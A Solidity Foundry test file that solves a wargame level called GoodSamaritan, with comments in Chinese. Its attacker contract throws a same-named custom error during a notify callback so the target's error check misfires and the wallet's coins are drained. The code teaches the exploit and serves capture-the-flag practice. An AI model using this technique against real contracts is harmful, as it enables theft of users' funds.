// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {GoodSamaritan, Coin, Wallet} from "../src/levels/GoodSamaritan.sol";
import {GoodSamaritanFactory} from "../src/levels/GoodSamaritanFactory.sol";

// 攻击合约：定义同名 error "NotEnoughBalance()"（selector 相同）
// 第一次 notify（donate10 转账后钱包仍有余额）revert → requestDonation 误判 → transferRemainder 全转
// 注意：不能用自身状态标记"第几次"——第一次 revert 会把标记写入一并回滚！
// 改用钱包余额区分：第一次 notify 时余额 > 0；transferRemainder 转账后余额 = 0
contract GoodSamaritanAttacker {
    error NotEnoughBalance();

    Coin public coin;
    address public wallet;

    constructor(GoodSamaritan gs) {
        coin = gs.coin();
        wallet = address(gs.wallet());
    }

    function attack(GoodSamaritan gs) external {
        gs.requestDonation();
    }

    function notify(uint256) external {
        if (coin.balances(wallet) > 0) {
            revert NotEnoughBalance();
        }
    }
}

// Level 27: GoodSamaritan —— 自定义 error 误判陷阱
// requestDonation 用 error selector 判断"余额不足"，攻击者抛同名 error 触发 transferRemainder 抽干钱包
contract Level27_GoodSamaritan_Test is Test {
    GoodSamaritanFactory public factory;
    GoodSamaritan public instance;
    Coin public coin;
    Wallet public wallet;

    function setUp() public {
        factory = new GoodSamaritanFactory();
        instance = GoodSamaritan(factory.createInstance(address(0)));
        coin = instance.coin();
        wallet = instance.wallet();
        assertEq(coin.balances(address(wallet)), 10 ** 6, "wallet should start with 1M coins");
    }

    function test_Solve() public {
        GoodSamaritanAttacker attacker = new GoodSamaritanAttacker(instance);
        attacker.attack(instance);

        assertEq(coin.balances(address(wallet)), 0, "wallet not drained");
        assertTrue(
            factory.validateInstance(payable(address(instance)), address(0)),
            "level 27 not cleared"
        );
    }
}
